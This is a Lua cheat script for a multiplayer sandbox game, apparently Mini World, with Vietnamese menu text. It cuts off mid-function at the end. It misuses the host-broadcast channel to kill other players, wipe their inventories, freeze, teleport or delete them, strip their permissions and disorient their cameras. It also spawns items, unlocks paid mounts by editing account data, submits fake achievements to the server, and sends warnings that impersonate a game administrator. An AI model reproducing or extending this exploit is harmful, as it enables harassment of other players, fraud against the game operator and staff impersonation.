    function NickModifyFrameModifyBtn_OnClick()
        if not editBox then return end
        local inputText = editBox:GetText()
        if inputText == "" then
            ShowGameTipsWithoutFilter("Nội dung nhập không được để trống")
            return
        end
        getglobal("NickModifyFrame"):Hide()
        editBox:Clear()
        restoreOriginalFunc()
        if callback then callback(inputText) end
    end

    function NickModifyFrameModifyBtn_OnClickCallbackAbroad()
        NickModifyFrameModifyBtn_OnClick()
    end

    function CancelNickBtn_OnClick()
        getglobal("NickModifyFrame"):Hide()
        restoreOriginalFunc()
    end
end

function zdbf()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập ID buff hợp lệ")
            return
        end
        ShowPlayerList(function(uin)
            if whitelist[uin] then
                ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                return
            end
            local tdata = {
                [1] = "buff",
                [2] = "addBuff",
                [3] = { uin, value, 1, 0 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end, "Buff người chơi")
    end)
end

function gypf()
    ShowPlayerList(function(targetUin)
        ShowTextInputSafe(function(text)
            local value = tonumber(text)
            if not value then
                ShowGameTipsWithoutFilter("Hãy nhập số skin hợp lệ")
                return
            end
            local skinId = "skin_" .. value
            local tdata = {
                [1] = "actor",
                [2] = "changeCustomModel",
                [3] = { targetUin, skinId }
            }
            pcall(function()
                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                ShowGameTipsWithoutFilter("#c00ffffĐã đặt cho người chơi " .. targetUin .. " Đặt skin: " .. skinId)
            end)
        end, "Nhập số skin (ví dụ 1 tương ứng skin_1)")
    end, "Chọn người chơi cần đặt skin")
end

function zdfx()
    ShowPlayerList(function(uin)
        local tdata = {
            [1] = "player",
            [2] = "changPlayerMoveType",
            [3] = { uin, 1 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Bay")
end

function zdgz()
    ShowPlayerList(function(uin)
    if whitelist[uin] then

        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        CurMainPlayer:setUin(uin)
                CurMainPlayer:setSpectatorMode(1)
                CurMainPlayer:setUin(AccountManager:getUin())
                CurMainPlayer:setSpectatorMode(0)
    end, "Chỉ định theo dõi")
end

function zxsw()
if not IsInMap() or not CurMainPlayer then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
local pickedActor = CurMainPlayer:GetPickActor()

if pickedActor then
    local objid = pickedActor:getObjId()
    local objType = pickedActor:getObjType()
    
    print("========== 准心指向 ==========")
    print("对象objid:", objid)
    print("对象类型:", objType)
    local commonNameList = {
    "ice_qicaihua_01", "140113_1", "pumpkin_fireworks2", "horse_3437",
    "horse_4506_3", "horse_4662_3","horse_4502","horse_4564_3","horse_4645_3","horse_4616_3","horse_4554_3","horse_3457","horse_4503"
}
    for i = 1, #commonNameList do
    local tdata = {
        [1] = "actor",
        [2] = "playBodyEffectByFile",
        [3] = {objid,commonNameList[i], true}
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    
    
    end
    ShowGameTipsWithoutFilter("#c00ff00Tâm ngắm chỉ vào đối tượng objid: " .. objid .. " đã phát hiệu ứng")
    print("==============================")
else
    print("没有准心指向的对象")
    ShowGameTipsWithoutFilter("#cFF0000Không có đối tượng nào tại tâm ngắm")
end
end
function zdjr()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")

GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng nhấc người\nBên phải bật và chọn mục tiêu", 
    "Đóng",
    nil, 
    function(userData, btnType)
        if btnType == 0 then 

            _G.xr_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng nhấc người")

            threadpool:work(function()
                threadpool:wait(0.5)
                if not _G.xr_enabled then
                    local num = ClientCurGame:getNumPlayerBriefInfo()
                    for i = 1, num do
                        local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
                        if briefInfo and briefInfo.uin and briefInfo.uin > 1000 then
                            local tdata = {}
                            tdata[1] = "player"
                            tdata[2] = "setActionAttrState"
                            tdata[3] = {briefInfo.uin, 1, true} 
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                            end)
                        end
                    end
                    ShowGameTipsWithoutFilter("#c00ffffĐã khôi phục di chuyển cho tất cả người chơi")
                end
            end)
        elseif btnType == 1 then 
            _G.xr_enabled = true

            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.xr_enabled = false
                return
            end

            LoadHomelandLuas()

            local uin_list = GetPlayerUinList()
            
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.xr_enabled = false
                return
            end

            local data = {
                visit = {
                    history_num = "Chọn mục tiêu cần nhấc",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end
            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần nhấc")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu nhấc người")
            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")
            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            function ctrl:EnterFriendHomeBtn_OnClick()
                GetInst("UIManager"):Close("HomeEventRecord")
                ctrl.EnterFriendHomeBtn_OnClick = originalFunc
                local targetUin = this:GetClientID()

                    if whitelist[targetUin] then
                        ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                        _G.xr_enabled = false 
                        return
                    end
                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi:" .. targetUin .. ", bắt đầu liên tục nhấc người lên đầu mình")
                threadpool:work(function()
                    local loopCount = 0
                    while _G.xr_enabled do
                        loopCount = loopCount + 1
                        local myX, myY, myZ = CurMainPlayer:getPosition(0, 0, 0)
                        local target_x, target_y, target_z = myX / 100, myY / 100 + 4, myZ / 100
                        local tdata1 = {
                            [1] = "player",
                            [2] = "setPosition",
                            [3] = { targetUin, target_x, target_y, target_z }
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata1) 
                        end)
                        local tdata2 = {}
                        tdata2[1] = "player"
                        tdata2[2] = "setActionAttrState"
                        tdata2[3] = {targetUin, 1, false}  
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata2) 
                        end)
                        threadpool:wait(0.01) 
                    end
                    
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp nhấc người đã kết thúc")
                end)
            end
        end
    end
)
end
function rwgx()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập số hợp lệ")
            return
        end
        local tdata1 = {
            [1] = "player",
            [2] = "setAtt",
            [3] = { AccountManager:getUin(), value, 1 }
        }
        local tdata2 = {
            [1] = "player",
            [2] = "setAtt",
            [3] = { AccountManager:getUin(), value, 2 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata1)
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata2)
    end)
end
function zhzq()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập ID thú cưỡi hợp lệ")
            return
        end
        CurMainPlayer:summonAccountHorse(value)
    end)
end
function wjdx()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập số hợp lệ (kích thước)")
            return
        end
        ShowPlayerList(function(uin)
            if whitelist[uin] then
                ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                return
            end
            local tdata = {
                [1] = "player",
                [2] = "setAtt",
                [3] = { uin, value, 21 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end, "Kích thước người chơi")
    end)
end
function wjsm()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập giá trị sinh lực hợp lệ")
            return
        end
        ShowPlayerList(function(uin)
            if whitelist[uin] then
                ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                return
            end
            local tdata1 = {
                [1] = "player",
                [2] = "setAtt",
                [3] = { uin, value, 1 }
            }
            local tdata2 = {
                [1] = "player",
                [2] = "setAtt",
                [3] = { uin, value, 2 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata1)
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata2)
        end, "Sinh lực người chơi")
    end)
end
function wjgjl()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập giá trị sức tấn công hợp lệ")
            return
        end
        ShowPlayerList(function(uin)
            if whitelist[uin] then
                ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                return
            end
            local tdata = {
                [1] = "player",
                [2] = "setAtt",
                [3] = { uin, value, 17 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end, "Sức tấn công người chơi")
    end)
end
function zddx()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập số hợp lệ (tỷ lệ thu phóng)")
            return
        end
        local player = CurMainPlayer
        player:setCustomScale(value)
        player:syncCustomScale()
        ShowGameTips("Đã đặt kích thước tùy chỉnh:" .. value, 3)
    end)
end
function bbqw()
    GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái lấy vật phẩm bằng ID\nBên phải lấy từ kho vật phẩm", 
    "Xác nhận", 
    nil, 
    function(userData, btnType)
        if btnType == 0 then 
            ShowTextInputSafe(function(text)
                if #text == 0 then 
                    ShowGameTipsWithoutFilter("Nội dung nhập không được để trống")
                    return 
                end
                
                local uin = AccountManager:getUin()
                local itemId, itemCount
                local commaPos = string.find(text, ",")
                if commaPos then
                    local parts = {}
                    for part in string.gmatch(text, "[^,]+") do
                        table.insert(parts, part)
                    end
                    itemId = tonumber(parts[1]) or 0
                    itemCount = tonumber(parts[2]) or 64
                else
                    itemId = tonumber(text) or 0
                    itemCount = 64
                end
                
                if itemId == 0 then
                    ShowGameTipsWithoutFilter("ID vật phẩm không hợp lệ")
                    return
                end

                local tdata = {
                    [1] = "backpack",
                    [2] = "addItem",
                    [3] = { uin, itemId, itemCount }
                }
                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                ShowGameTipsWithoutFilter(string.format("Thêm vật phẩm: %d Số lượng: %d", itemId, itemCount))
            end, "Nhập ID vật phẩm,số lượng (ví dụ 123,64)")
        elseif btnType == 1 then 
            threadpool:work(function()
                local isInGame = ClientCurGame:isInGame()
                if isInGame then
                    local param = {
                        useLibrary = 2,
                        sstype = {modpacketid = "", modlib = false}
                    }
                    param.callback = function(ID)
                        if ID and ID ~= 0 then
                            local itemDef = ItemDefCsv:get(ID)
                            if itemDef then
                                local tdata = {}
                                tdata[1] = "backpack"
                                tdata[2] = "addItem"
                                tdata[3] = {AccountManager:getUin(), ID, itemDef.StackMax}
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                ShowGameTipsWithoutFilter("#cFF7aad" .. itemDef.Name .. "Đã thêm thành công")
                            end
                        end
                    end
                    GetInst("MiniUIManager"):OpenUI("ResourceSelectorFrame", "miniui/miniworld/ugc_resourceselector", "ResourceSelectorFrameAutoGen", param)
                else
                    ShowGameTipsWithoutFilter("Chưa vào bản đồ, không thể sử dụng")
                end
            end)
        end
    end
)
end

function wqpf()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập số ID skin hợp lệ")
            return
        end
        local uin = AccountManager:getUin()
        SandboxMgr:sendToHost(
            "UPDATE_WEAPON_SKIN_INFO_HOST",
            '{"uin":"' .. uin .. '","skinList":{"' .. uin .. '":[' .. value .. ',' .. value .. ',' .. value .. ',' .. value .. ',' .. value .. ',' .. value .. ',' .. value .. ',' .. value .. ']}}'
        )
    end)
end

function zhcw()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập ID thú cưng hợp lệ")
            return
        end
        CurMainPlayer:summonPet(1000, AccountManager:getUin() .. "_0", value, 5, 3, '#b#RCúp Fiji')
    end)
end

function qhdw()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập ID đội hợp lệ (dạng số)")
            return
        end
        local tdata = {
            [1] = "team",
            [2] = "changePlayerTeam",
            [3] = { AccountManager:getUin(), value }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end)
end
      
function zdpf()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập số skin hợp lệ")
            return
        end
        local skinId = "skin_" .. value
        local tdata = {
            [1] = "actor",
            [2] = "changeCustomModel",
            [3] = { AccountManager:getUin(), skinId }
        }
        pcall(function()
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end)
    end, "Nhập số skin (ví dụ 1 tương ứng skin_1)")
end
        
        
function jqms()

GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái tắt\nBên phải bật\nPhải tắt trước khi rời phòng",
    "Đóng",  
    nil,   
    function(userData, btnType)
        if btnType == 0 then 
            _G.spectate_loop_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Vòng lặp đã dừng")
            if CurMainPlayer then
                local myUin = AccountManager:getUin()
                CurMainPlayer:setUin(myUin)
                ShowGameTipsWithoutFilter("Đã tắt")
            end

        elseif btnType == 1 then 
            _G.spectate_loop_enabled = true
            ShowGameTipsWithoutFilter("#c00ffffĐã bật")

            threadpool:work(function()
                while _G.spectate_loop_enabled do

                    getglobal("BattlePrepareFrame"):Show()
                    getglobal("BattlePrepareFrameStartGame"):Show()
                    getglobal("BattlePrepareFrameTips"):SetText("Chế độ trước trận")

                    CurMainPlayer:setUin(ClientCurGame:getHostUin())

                    threadpool:wait(0.1)
                end
            end)

        end
    end
)
end

function jzgj()
    local tdata = {
        [1] = "gamerule",
        [2] = "setAttackPlayerMode",
        [3] = { 1 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function dtzl()
    local tdata = {
        [1] = "gamerule",
        [2] = "setGravityFactor",
        [3] = { 0.1 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function gbtq1()
    local tdata = {
        [1] = "gamerule",
        [2] = "setWeather",
        [3] = { 1 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function gbtq2()
    local tdata = {
        [1] = "gamerule",
        [2] = "setWeather",
        [3] = { 3 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function gbtq3()
    local tdata = {
        [1] = "gamerule",
        [2] = "setWeather",
        [3] = { 5 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function gbtq4()
    local tdata = {
        [1] = "gamerule",
        [2] = "setWeather",
        [3] = { 6 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function wfgj()
    local tdata = {
        [1] = "player",
        [2] = "setActionAttrState",
        [3] = { AccountManager:getUin(), 64, false }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function qtxr()
    if not IsInMap() or not CurMainPlayer then
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        return
    end
    local num = ClientCurGame:getNumPlayerBriefInfo()
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local new_x, new_y, new_z = x / 100, y / 100, z / 100
    
    for i = 1, num do
        local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
        if briefInfo and briefInfo.uin and briefInfo.uin > 1000 then
            local tdata = {
                [1] = "player",
                [2] = "setPosition",
                [3] = { briefInfo.uin, new_x, new_y, new_z }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end
    end
end

function szfs()
    local tdata = {
        [1] = "player",
        [2] = "setAtt",
        [3] = { AccountManager:getUin(), 99999999, 22 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function czgw()
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local new_x, new_y, new_z = x / 100, y / 100, z / 100
    local tdata = {
        [1] = "world",
        [2] = "spawnMob",
        [3] = { new_x, new_y, new_z, 3517, 1, true }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function phfk()
    if not IsInMap() or not CurMainPlayer then
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        return
    end
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local gridX, gridY, gridZ = x / 100, y / 100, z / 100
    
    local startPos = { x = gridX - 25, y = gridY - 50, z = gridZ - 25 }
    local endPos = { x = gridX + 24, y = gridY + 49, z = gridZ + 24 }
    
    local tdata = {
        [1] = "area",
        [2] = "clearAllBlockAreaRange",
        [3] = { startPos, endPos, 0 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function wjsb()
    ShowPlayerList(function(uin)
    if whitelist[uin] then

        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "player",
            [2] = "setGameResults",
            [3] = { uin, 2 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Người chơi thất bại")
end

function wjtx()
    ShowPlayerList(function(uin)
        for i = 1, #effectNameList do
            local tdata = {
                [1] = "actor",
                [2] = "playBodyEffectByFile",
                [3] = { uin, effectNameList[i], true }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end
    end, "Hiệu ứng người chơi")
end

function jbwj()
    ShowPlayerList(function(uin)
    if whitelist[uin] then

        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "actor",
            [2] = "playerHurt",
            [3] = { AccountManager:getUin(), uin, 1.8e+308, 0 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Người chơi tử vong")
end

function kjzq()

local accountData = AccountManager:getAccountData().Account

local BillDataSvr = accountData.BillDataSvr

local horseIds = {
    3437,3496,4532,4587,4566,4624,4502,3459,4520,4561,3440,4595,3245
}

BillDataSvr.UnlockRiderInfoNum = #horseIds

local newRiderInfo = {}

for i, horseId in ipairs(horseIds) do
    newRiderInfo[i] = {
        RiderID = horseId, 
        RiderLevel = 1, 
    }
end

BillDataSvr.UnlockRiderInfo = newRiderInfo

if accountData.leveldb then
    local leveldbRiderInfo = {}
    for _, horseId in ipairs(horseIds) do
        table.insert(leveldbRiderInfo, {
            RiderID = horseId,
            RiderLevel = 1,
        })
    end
    accountData.leveldb.UnlockRiderInfo = leveldbRiderInfo
end


end


function bfyx()
if not IsInMap() or not CurMainPlayer then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
local new_x = x / 100
local new_y = y / 100
local new_z = z / 100

CurWorld:playSoundAndParticleEffect(new_x, new_y, new_z, 'pvp.kill_6', 100, 50, 0, new_x, new_y, new_z, 0, 1, 100)
end

function sqxz()
Rxz = {1001, 1002, 1003, 1004, 1005, 1006, 1008, 1010, 1011, 1012, 1014, 1015, 1017, 1018, 1019, 1020}

    for dm = 1, #Rxz do
        if Rxz[dm] then
            ArchievementGetInstance().func:Report2Server(Rxz[dm], {pos = 838384, add = 2001, count = 2001})
        end
    end   
    end
    
    
local is_tjsw_active = false
function tjsw()
    is_tjsw_active = not is_tjsw_active
    if not is_tjsw_active then
        ShowGameTipsWithoutFilter("#cff5555[Thần uy] ĐÃ TẮT")
        return
    end
    ShowGameTipsWithoutFilter("#c00ff00[Thần uy] ĐÃ BẬT (Tạo vòng sét quanh người)")
    threadpool:work(function()
        while is_tjsw_active do
            if not ClientCurGame or not ClientCurGame:isInGame() then
                is_tjsw_active = false
                break
            end
            if CurMainPlayer then
                local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
                local center_x = x / 100
                local center_y = y / 100
                local center_z = z / 100

                local a_rad = 6.0
                local b_rad = 4.0
                local points = 7

                for i = 0, points - 1 do
                    local angle = (i / points) * math.pi * 2
                    local offset_x = math.cos(angle) * a_rad
                    local offset_z = math.sin(angle) * b_rad
                    local new_x = center_x + offset_x
                    local new_y = center_y
                    local new_z = center_z + offset_z

                    pcall(function()
                        CurWorld:playSoundAndParticleEffect(
                            new_x, new_y, new_z, 0, 0, 0, 0, 
                            new_x, new_y, new_z, 
                            'particles/aotu_06_leishenzhichui.ent', 1, 20
                        )
                    end)
                end
            end
            threadpool:wait(1.5)
        end
    end)
end

function qcbf()
    local uin = AccountManager:getUin()
    if not uin then
        ShowGameTipsWithoutFilter("#cff0000Không lấy được UIN người chơi")
        return
    end
    local tdata = {
        [1] = "buff",
        [2] = "clearAllBuff",
        [3] = { uin }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    ShowGameTipsWithoutFilter("#c00ff00[DEAD] Đã xóa toàn bộ buff!")
end


function bcfhd()
if not IsInMap() or not CurMainPlayer then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
local base_x = x / 100
local base_y = y / 100
local base_z = z / 100
ShowPlayerList(function(uin)
if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        tdata = {}
    tdata[1] = "player";
    tdata[2] = "setRevivePoint";
    tdata[3] = {uin,base_x,base_y,base_z}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Chỉ định điểm hồi sinh của người chơi")
    end

function fhxk()
    ShowGameTipsWithoutFilter("Chức năng hồi sinh hư không")
end

function jzyd()
    ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "actor",
            [2] = "setActionAttrState",
            [3] = { uin, PLAYERATTR.ENABLE_MOVE, false }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Cấm di chuyển")
end

function gbqx()
    ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local flags = { 2, 4, 8, 16, 256, 2048 }
        for _, flag in ipairs(flags) do
            local tdata = {
                [1] = "player",
                [2] = "setActionAttrState",
                [3] = { uin, flag, false }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end
    end, "Tắt quyền")
end

function wjxz()
    ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "player",
            [2] = "rotateCamera",
            [3] = { uin, -999994890, -9999999 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Xoay người chơi")
end

function tjbf()
    ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "buff",
            [2] = "addBuff",
            [3] = { uin, 46, 1, 0 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Giam giữ người chơi")
end

function qcwj()
    ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "world",
            [2] = "despawnActor",
            [3] = { uin }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Xóa người chơi")
end

function jgwj()
    ShowPlayerList(function(uin)
        local tdata = {
            [1] = "player",
            [2] = "notifyGameInfo2Self",
            [3] = { uin, "#RTôi là quản trị viên Mini, phát hiện bạn vi phạm; cảnh cáo lần một, lần hai sẽ xử lý trực tiếp" }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        ShowGameTipsWithoutFilter("#c00ff00Đã gửi cảnh cáo đến người chơi: " .. tostring(uin))
    end, "Cảnh cáo người chơi")
end



function ddjt()
    ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "player",
            [2] = "shakeCamera",
            [3] = { uin, 10000, 1000 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Rung camera")
end

function fjhmd()
    ShowPlayerList(function(uin)
        if whitelist[uin] then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
            return
        end
        local tdata = {
            [1] = "world",
            [2] = "despawnActor",
            [3] = { uin }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        ShowGameTipsWithoutFilter("#c00ff00Đã đưa vào danh sách đen: " .. tostring(uin))
    end, "Đưa vào danh sách đen")
end

function zdzl()
    ShowPlayerList(function(uin)
        if whitelist[uin] then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
            return
        end
        local tdata = {
            [1] = "player",
            [2] = "playAct",
            [3] = { uin, 9 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        ShowGameTipsWithoutFilter("#c00ff00Đã buộc người chơi bò xuống: " .. tostring(uin))
    end, "Buộc người chơi bò xuống")
end

function qkwjbb()
    ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "backpack",
            [2] = "clearAllPack",
            [3] = { uin }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Xóa sạch túi đồ người chơi")
end


local is_qcwp2_active = false
function qcwp2()
    is_qcwp2_active = not is_qcwp2_active
    if not is_qcwp2_active then
        ShowGameTipsWithoutFilter("#cff5555[Lặp xóa vật phẩm] ĐÃ TẮT")
        return
    end
    ShowGameTipsWithoutFilter("#c00ff00[Lặp xóa vật phẩm] ĐÃ BẬT (Chu kỳ 2s)")
    threadpool:work(function()
        while is_qcwp2_active do
            if not ClientCurGame or not ClientCurGame:isInGame() then
                is_qcwp2_active = false
                break
            end
            if CurMainPlayer then
                local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
                local new_x, new_y, new_z = x / 100, y / 100, z / 100
                local range = 1000
                local tdata = {
                    [1] = "world",
                    [2] = "despawnItemByBox",
                    [3] = {
                        new_x - range, new_y - range, new_z - range,
                        new_x + range, new_y + range, new_z + range
                    }
                }
                pcall(function()
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                end)
            end
            threadpool:wait(2.0)
        end
    end)
end

function zdcsrl()
    ShowPlayerList(function(uin)
        local uin_ = uin
    end, "Dịch chuyển một người")
end

function dffz()
